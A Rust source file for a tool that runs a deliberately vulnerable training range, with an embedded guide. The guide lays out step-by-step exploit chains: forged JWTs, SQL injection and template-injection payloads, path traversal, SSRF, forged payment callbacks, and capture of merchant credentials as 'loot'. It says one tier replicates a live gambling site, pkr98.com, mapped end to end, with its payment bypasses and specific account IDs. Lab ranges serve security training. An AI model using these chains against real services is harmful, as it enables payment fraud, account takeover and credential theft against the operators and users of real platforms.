use skill::*;
use std::path::PathBuf;

const TIERS: &[(&str, u16)] = &[
    ("hub", 9100), ("auth", 9101), ("wallet", 9102), ("dealer", 9103), ("aggregator", 9104),
    ("rpc", 9105), ("search", 9106), ("dev", 9107), ("productivity", 9108), ("metrics", 9109),
    ("archive", 9110), ("messages", 9111), ("files", 9112), ("fs", 9113), ("db", 9114),
    ("jazzcash", 9115), ("pkr-oss", 9116), ("pkr-edge", 9117), ("pkr-member", 9118),
    ("pkr-finance", 9119), ("pkr-game", 9120), ("pkr-lobby", 9121), ("pkr-misc", 9122),
    ("pkr-gamesrv", 9123), ("ftp", 2121), ("smtp", 2525), ("imap", 9143), ("irc", 6667),
];

pub fn skill() -> Skill {
    Skill {
        name: "hack-range",
        summary: "Run and control the deliberately vulnerable multi-tier range in servers/hack-range.",
        dir: "mcode/skills/security/hack-range",
        ops: &[
            Op { name: "start", summary: "Start the range (28 services, one process).", usage: "start [--data DIR] [--reset]", run: start },
            Op { name: "stop", summary: "Stop the process holding the hub port.", usage: "stop", run: stop },
            Op { name: "status", summary: "Which tiers answer right now.", usage: "status", run: status },
            Op { name: "reset", summary: "Stop, wipe the stores, reseed, start.", usage: "reset [--data DIR]", run: reset },
            Op { name: "tiers", summary: "The port map.", usage: "tiers", run: tiers },
        ],
    }
}

fn server() -> PathBuf {
    repo_root().join("mcode/servers/hack-range/server.py")
}

fn data(args: &Args) -> String {
    args.val("data").unwrap_or_else(|| state_dir().join("range").display().to_string())
}

fn start(args: &Args) -> Result<String, String> {
    if tcp_open("127.0.0.1", 9100, 300) {
        return Ok("range already up on :9100".into());
    }
    let path = server();
    if !path.is_file() {
        return Err(format!("missing {}", path.display()));
    }
    let data = data(args);
    let mut argv = vec!["-u".to_string(), path.display().to_string(), "--data".into(), data.clone()];
    if args.flag("reset") {
        argv.push("--reset".into());
    }
    let borrowed: Vec<&str> = argv.iter().map(String::as_str).collect();
    let pid = spawn("python3", &borrowed)?;
    for _ in 0..40 {
        if tcp_open("127.0.0.1", 9100, 250) {
            return Ok(format!("range up: pid {pid}, data {data}, hub http://127.0.0.1:9100/"));
        }
        std::thread::sleep(std::time::Duration::from_millis(250));
    }
    Err(format!("started pid {pid} but :9100 never answered; check the log"))
}

fn stop(_args: &Args) -> Result<String, String> {
    let out = sh("ss", &["-ltnp"])?.ok()?;
    let mut killed = Vec::new();
    for line in out.lines().filter(|line| line.contains(":9100 ") || line.contains(":9100\t")) {
        if let Some(pid) = line.split("pid=").nth(1).and_then(|rest| rest.split(',').next()) {
            if sh_ok("kill", &[pid]).map(|_| true).unwrap_or(false) {
                killed.push(pid.to_string());
            }
        }
    }
    if killed.is_empty() {
        return Ok("nothing listening on :9100".into());
    }
    Ok(format!("stopped pid {}", killed.join(", ")))
}

fn status(_args: &Args) -> Result<String, String> {
    let up: Vec<&str> = TIERS.iter().filter(|(_, port)| tcp_open("127.0.0.1", *port, 200)).map(|(name, _)| *name).collect();
    let down: Vec<&str> = TIERS.iter().filter(|(_, port)| !tcp_open("127.0.0.1", *port, 200)).map(|(name, _)| *name).collect();
    Ok(format!("up ({}/{}): {}\ndown: {}", up.len(), TIERS.len(), up.join(", "), if down.is_empty() { "—".into() } else { down.join(", ") }))
}

fn reset(args: &Args) -> Result<String, String> {
    let _ = stop(args);
    std::thread::sleep(std::time::Duration::from_millis(400));
    let path = server();
    let data = data(args);
    let script = path.display().to_string();
    let borrowed = ["-u", script.as_str(), "--data", data.as_str(), "--reset"];
    let pid = spawn("python3", &borrowed)?;
    for _ in 0..60 {
        if tcp_open("127.0.0.1", 9100, 250) {
            return Ok(format!("range reset: pid {pid}, data {data}, re-seeded"));
        }
        std::thread::sleep(std::time::Duration::from_millis(250));
    }
    Err(format!("reset started pid {pid} but :9100 never answered"))
}

fn tiers(_args: &Args) -> Result<String, String> {
    let mut out = String::from("tier           port  protocol\n");
    for (name, port) in TIERS {
        let protocol = match *name {
            "ftp" => "FTP",
            "smtp" => "SMTP",
            "imap" => "IMAP",
            "irc" => "IRC",
            _ => "HTTP",
        };
        out.push_str(&format!("{name:<14} {port:>5}  {protocol}\n"));
    }
    Ok(out)
}


/// The instructions for this skill: the former `skill.md` / `SKILL.md`, embedded. `guide` returns it.
pub const GUIDE: &str = "# hack-range\n\nA runnable, deliberately vulnerable multi-tier stack. Every tier is a real process\n(`server.py`), every protocol is real (HTTP/1.1, SMTP, IMAP, FTP, IRC), and every\nstore is a real SQLite database (`range.db`) plus a real files/git tree. Nothing is\nmocked and nothing is faked: the flaws are the bugs production services actually ship.\n\n## Where the code lives\n\n```\nservers/hack-range/server.py   the whole range: every tier, every protocol, one process\nservers/hack-range/pkr98.py    the pkr98 platform replica + the Cocos game bridge\nservers/hack-range/wallet.py   the double-entry ledger\nservers/hack-range/payments/   node, php and laravel JazzCash gateways (real integration code)\nskills/hack-range/scripts/     the drivers: drive.py, pkr_drive.py, pkr_payproof.py, capture.py\n```\n\nState is `~/.local/share/mcode/range/range.db` (one store for every tier).\n\n## Run\n\nPaths below are from the repo root (`/home/roxy/mcode`).\n\n```sh\npython3 mcode/servers/hack-range/server.py --reset --data /tmp/opencode/rd   # fresh seed\npython3 mcode/servers/hack-range/server.py --data /tmp/opencode/rd           # keep state\n```\n\nOne process hosts every tier on its own loopback port. Reset = kill the pid holding\n`:9100`, then rerun with `--reset`.\n\n## Tiers and ports\n\n| Tier          | Port | Real protocol | Deliberate flaw |\n|---------------|-----:|---------------|-----------------|\n| hub           | 9100 | HTTP          | directory of everything, no auth |\n| auth          | 9101 | HTTP          | `alg:none` JWT accepted; LDAP bind never checks the password |\n| wallet        | 9102 | HTTP          | double-entry ledger, **real** production bugs (below) |\n| dealer        | 9103 | HTTP          | time-seeded RNG; `/debug` leaks seed + HMAC key; open `/internal/settle` |\n| aggregator    | 9104 | HTTP          | provider launch is an SSRF |\n| rpc           | 9105 | HTTP          | `/admin` leaks the live key; case-bypassed method allowlist |\n| search        | 9106 | HTTP          | `?url=` fetches anything (SSRF) |\n| dev           | 9107 | HTTP          | `/ci/token` leak; unsigned `/api/deploy` = command exec; git objects exposed |\n| productivity  | 9108 | HTTP          | page IDOR; `?path=` traversal out of the file root |\n| metrics       | 9109 | HTTP          | secrets rendered as label values |\n| archive       | 9110 | HTTP          | `?file=../` traversal |\n| messages      | 9111 | HTTP          | `{{ expr }}` template is `eval`'d in module globals (SSTI → RCE) |\n| files         | 9112 | HTTP          | unauthenticated `PUT` writes the served tree |\n| fs            | 9113 | HTTP          | `?path=../../` escapes the scoped root |\n| db            | 9114 | HTTP          | `/query` runs any SQL; `/safe` is string-interpolated |\n| jazzcash      | 9115 | HTTP          | Node + PHP + Laravel payment gateways: forged callback → free product, order IDOR, SQLi, card capture, salt leak |\n| pkr-oss       | 9116 | HTTP          | static bucket (Alibaba OSS shape): `/cocos/config_data.json` is sealed with a key the public bundle ships |\n| pkr-edge      | 9117 | HTTP          | APISIX/OpenResty shape: `x-env-go-biz-*` alone picks the backend, CORS `*` with credentials |\n| pkr-member    | 9118 | HTTP          | username-only `temporaryAccountLogin`; `useridx` IDOR on info, security status, devices |\n| pkr-finance   | 9119 | HTTP          | unsigned deposit callback decides the amount; negative claim pays out; claim IDOR |\n| pkr-game      | 9120 | HTTP          | `gameApi/login` accepts any `useridx`: play on another account's balance |\n| pkr-lobby     | 9121 | HTTP          | `domainMatch` fetches any URL (SSRF); `/netstat/point/get/static` leaks the service map |\n| pkr-misc      | 9122 | HTTP          | yuebao/messages/agent/club behind the same header routing and the same IDOR pattern |\n| pkr-gamesrv   | 9123 | HTTP          | the real Cocos engine per session; `/slots/debug` returns the live RNG seed |\n| ftp           | 2121 | FTP           | anonymous login; `RETR` any file (no chroot) |\n| smtp          | 2525 | SMTP          | open relay |\n| imap          | 9143 | IMAP          | `LOGIN` accepts any password; mailbox readable |\n| irc           | 6667 | IRC           | `#ops` topic leaks the deploy token; no auth |\n\n`domain_routes` exists in the DB but has no assigned port.\n\n## pkr98: the platform replica\n\nThe live pkr98.com was mapped end to end (Cloudflare → Alibaba OSS; Route53 → CloudFront →\nAlibaba WAF → Kubernetes → APISIX/OpenResty → Go microservices). Those hops are reproduced\nhere as real processes:\n\n```\npkr-oss  :9116   the bucket: lobby shell, /cocos/config_data.json, /assets/theme-0/*.js,\n                 x-oss-* headers, Cloudflare cache headers, 404 that bounces to /\npkr-edge :9117   the gateway: routes /hall/api/* by x-env-go-biz-<service> only, sets\n                 acw_tc + x-trace-id + x-saas-server-id, CORS *, openresty 404\n   ├─ pkr-member  :9118   63 member endpoints (login, identity, devices, accounts)\n   ├─ pkr-finance :9119   62 finance endpoints (channels, orders, callbacks, claims, ledger)\n   ├─ pkr-game    :9120   15 gameCenter endpoints (gold, gameApi launch, catalog)\n   ├─ pkr-lobby   :9121   lobby + netstat + domain (game list, choose-bank, domainMatch)\n   ├─ pkr-misc    :9122   active/message/club/yuebao/agent/backstage/statistics\n   └─ pkr-gamesrv :9123   the game: one real `cocos-rust` process per session\n```\n\nMoney moves only through the range's double-entry ledger (`pkr_wallet.db`, all accounts\nPKR, `house:pkr` as the counter-account). `finance/ledger/reconcile` is `ok: true` until an\nexploit lands.\n\n### The chain, in order\n\n1. `GET :9116/assets/theme-0/*.js` ships `OSS_KEY`; `GET /cocos/config_data.json` is\n   sealed with it → decrypt → the internal service map and the JazzCash merchant id.\n2. `POST :9117/hall/api/member/temporaryAccountLogin {\"username\":\"xoul2327\"}` → token,\n   no password, no OTP.\n3. `POST /hall/api/member/v2/user/info {\"useridx\":514524601}` → another account (IDOR).\n4. `POST /hall/api/gameCenter/gameApi/login {\"useridx\":514524601}` → a live session on\n   that account's balance.\n5. `POST /hall/api/finance/pay/offlineOrderV4` → order; `POST /finance/pay/notify\n   {\"orderNo\":…,\"amount\":20000}` credits 20,000 PKR for a 200 PKR order.\n6. `POST /hall/api/finance/claim/applyClaim {\"amount\":-500}` → a negative withdrawal pays\n   out as a deposit; `claim/claimDetail {\"claimId\":…}` reads anyone's claim.\n7. `POST /slots/spin` then `/slots/debug` → the RNG seed for the spin in flight, so the\n   reels are known before they stop.\n\n`scripts/pkr_drive.py` runs the whole chain against a live range (39 assertions) and prints the\nproof JSON.\n\n### Why a tampered deposit returns a parameter error\n\nJazzCash callbacks carry `pp_SecureHash`, an HMAC-SHA256 over the pp_ fields keyed by the\nmerchant salt. Edit `pp_Amount` and the MAC no longer matches, so the merchant answers\n`err_code 12007 invalid pp_SecureHash` — the \"parameter error\". The salt itself is not a\nsecret here: `/cocos/config_data.json` hands it out (sealed with the key the public bundle\nships), so the hash can be recomputed. That only moves the failure to `err_code 1210 amount\nmismatch`, because a correct build compares the signed amount to the order row.\n\nMoney comes from builds that never bind the amount:\n\n| channel | `verify` | what the callback trusts | result on a 200 PKR order |\n|---|---|---|---|\n| 540192 JAZZCASH【HOT】 | `full` | pp_Amount is inside the MAC, and equal to the order | 12007 on edit; 1210 even when re-signed |\n| 480226 EASYPAISA【HOT】 | `partial` | MAC whitelist omits `pp_Amount` | `pp_Amount=2000000` credits 20,000 PKR |\n| 870188 / 900188 / 1500188 | `legacy` | the old callback checks no hash | `pp_Amount=5000000` credits 50,000 PKR |\n\n`scripts/pkr_payproof.py` proves all five outcomes (11 assertions), including the control where the\ncorrect 20,000 paisa settles 200 PKR and the ledger still reconciles.\n\n## Wallet: a real ledger, not a demo\n\nThe wallet is a small but genuine payments service:\n\n- **Double-entry ledger.** `ledger` is append-only. A balanced `transfer` writes\n  exactly two legs (debit source / credit destination) that sum to zero.\n  `accounts.balance_cents` is a cache derived from the ledger; `GET /reconcile`\n  recomputes it and reports any drift or any transaction whose legs do not sum to zero.\n- **Atomicity.** `transfer` uses `BEGIN IMMEDIATE`, so the balance check and the post\n  cannot interleave.\n- **Idempotency.** Writes accept `Idempotency-Key`; `txns.request_hash` stores the\n  payload digest.\n- **Holds, refunds, audit.** Withdrawals take a hold; refunds reverse a transfer;\n  every action is appended to `audit`.\n- **Auth.** Bearer JWT for callers, plus an internal HMAC (`x-internal-hmac =\n  HMAC-SHA256(body, hmac_key)`) for `/admin/*`. The key is in the DB and leaks through\n  the dealer `/debug`, the IRC topic, and the metrics/db tiers — privilege is reached\n  through the chain, never guessed.\n\n### The shipped bugs (each one reproduced by `scripts/drive.py`)\n\n1. **IDOR** — `GET /accounts/<code>` returns any account to any token\n   (`viewer: mallory` reads `ACCT-ADMIN`).\n2. **Negative adjust** — `POST /accounts/<code>/credit` exposes the internal adjustment\n   with no HMAC and no sign check: `{\"cents\": -50000}` drains the account.\n3. **TOCTOU withdraw** — `withdraw` reads the balance in one connection and posts in\n   another. N concurrent `withdraw`s all pass the check and overdraw the account.\n4. **Idempotency replay** — `refund` looks up the key outside the write transaction.\n   The same `Idempotency-Key` posted concurrently settles many times.\n5. **Hold double-capture** — a hold does not reserve balance and is not re-checked on\n   capture, so one balance backs several captures.\n6. **Single-leg ledger** — `withdraw` posts only the account leg, so `reconcile` reports\n   the transaction as unbalanced after the exploit.\n\n`GET /reconcile` is clean before exploitation (`ok: true`) and dirty afterward\n(`ok: false`, `unbalanced_txns: [...]`) — the ledger itself is the proof of damage.\n\n## jazzcash: three real gateways, one tier (9115)\n\nThe `payments/` directory holds three real JazzCash integrations verbatim; `server.py`\nserves an attackable equivalent of each on port 9115.\n\n| Prefix | Modelled source | Bugs |\n|---|---|---|\n| `/node/*` | `payments/node` (Node hosted-checkout) | a callback that omits `pp_SecureHash` is trusted; amount mismatch still marks paid; order IDOR; `/node/debug` leaks the setup token + salt |\n| `/php/*` | `payments/php` (PHP REST v2.0) | SQL injection on `product_id`; card/CNIC captured client-side and stored in plaintext; `/php/cards` dumps them |\n| `/laravel/*` | `payments/laravel` (akcybex/laravel-jazzcash) | `pp_HashKey` (the integrity salt) is shipped to the browser; the response handler never verifies `pp_SecureHash` |\n\nFlows that flip an order to paid without paying:\n\n```\nPOST /node/pay/<id>                       -> signed order {fields, txn}\nPOST /node/pay/return                     -> {pp_TxnRefNo, pp_ResponseCode:\"000\", pp_Amount:\"20000\"}\n                                             (no pp_SecureHash -> trusted) -> paid + real download_url + file_password\nGET  /node/pay/status/<txn>               -> IDOR: any order, download link + file password\nGET  /node/debug                          -> {setup_token, merchant_id, password, integrity_salt}\nGET  /php/checkout.php?product_id=1 OR 1=1                                   -> all products\nGET  /php/checkout.php?product_id=0 UNION SELECT 1,name,password,role,'0',1 FROM users  -> user dump\nPOST /php/checkout.php {ccNo,cvv,CNIC}    -> captured + echoed; GET /php/cards dumps every card\nGET  /laravel/checkout?amount=200         -> fields whose pp_HashKey IS the salt\nPOST /laravel/callback {pp_TxnRefNo, pp_ResponseCode:\"000\"}                 -> completed (no hash check)\n```\n\nSeeded: merchant `MC42918`, password `jc-merchant-pass-77`, salt\n`jc-integrity-9f3a1c`, setup token `SETUP-5d2e8b71c4`. Node products\n`t20-wc-2024-patch` (Rs.200, download `https://clksz.com/MUZAMIL`, password\n`MUZAMILx2024`) and `wi-2026-kit`; PHP products 1–4 (Mens Shoes … Power Laptop).\nReal install/setup steps for all three original servers are in `payments/README.md`.\n\n### Capture: the merchant account goes into the system\n\nWhen the hack runs (`scripts/drive.py`), the account is registered in two real sinks:\n\n- the range's own `loot` table — `POST http://127.0.0.1:9100/loot`, read back with\n  `GET /loot` or `GET /loot/<kind>`;\n- the mcode host state — `scripts/capture.py` writes\n  `~/.mcode/loot/jazzcash-merchant.json` (0600) and appends `index.jsonl`.\n\nRead it back with `roma-loot jazzcash` (or `roma-loot --range` for the live DB). The\ncaptured record is `{merchant_id, password, integrity_salt, setup_token, post_url}`,\nwith `salt_confirmed` proving the Laravel `pp_HashKey` leak matches the live salt.\n\n## Secrets (seeded)\n\n```\nhmac_key        dealer-hmac-3f9c   # wallet /admin HMAC — leaked by dealer /debug + IRC\nrpc_key         rpc_live_9e1f4d2b\nsmtp_key        smtp_live_44c1\ndeploy          deploy_live_77aa31 # IRC #ops topic + dev /ci/token\nreset token     RST-7f3c9a         # IMAP, alice's inbox\nprovider keys   pg_live_8123, pragmatic_live_9912   # productivity page 2\n```\n\n## Attack chain\n\n```\nauth   : forge alg:none with role=admin (or LDAP-bind admin with any password)\nwallet : IDOR read ACCT-ADMIN; race withdraw; replay refund; drain via negative credit\ndealer : read /debug (seed + hmac_key); POST /internal/settle to mint balance\nwallet : use the leaked hmac_key to sign /admin/adjust\naggregator -> search -> metrics : SSRF to the dealer/debug and metrics secrets\nmessages: {{ __import__('os').popen(...) }} -> RCE\narchive / productivity / fs / ftp: path traversal to range.db and salaries.csv\nimap   : LOGIN alice <anything> -> reset token\nsmtp   : open relay\nirc    : JOIN #ops -> deploy token; dev /api/deploy -> RCE; dev /ci/token\nrpc    : eth_getBlockByNumber with the leaked key (case bypass on the allowlist)\ndb     : /query any SQL; /safe injection\nfiles  : unauthenticated PUT\n```\n\n`scripts/drive.py` runs every step against a live range and prints the proof JSON. It exits 0\non a clean run.\n\n## Reset\n\n```sh\nP=$(ss -ltnp | grep ':9100' | grep -oE 'pid=[0-9]+' | cut -d= -f2); kill \"$P\"\npython3 mcode/servers/hack-range/server.py --reset --data /tmp/opencode/rd\n```\n\n`--reset` wipes `range.db`, `pkr_wallet.db`, the files tree, and the git repo, then reseeds accounts\n(ACCT-ALICE 1000c, ACCT-BOB 500c, ACCT-ADMIN 250000c, SETTLEMENT as the counter-account),\nmail, secrets, pages, and the repo.";
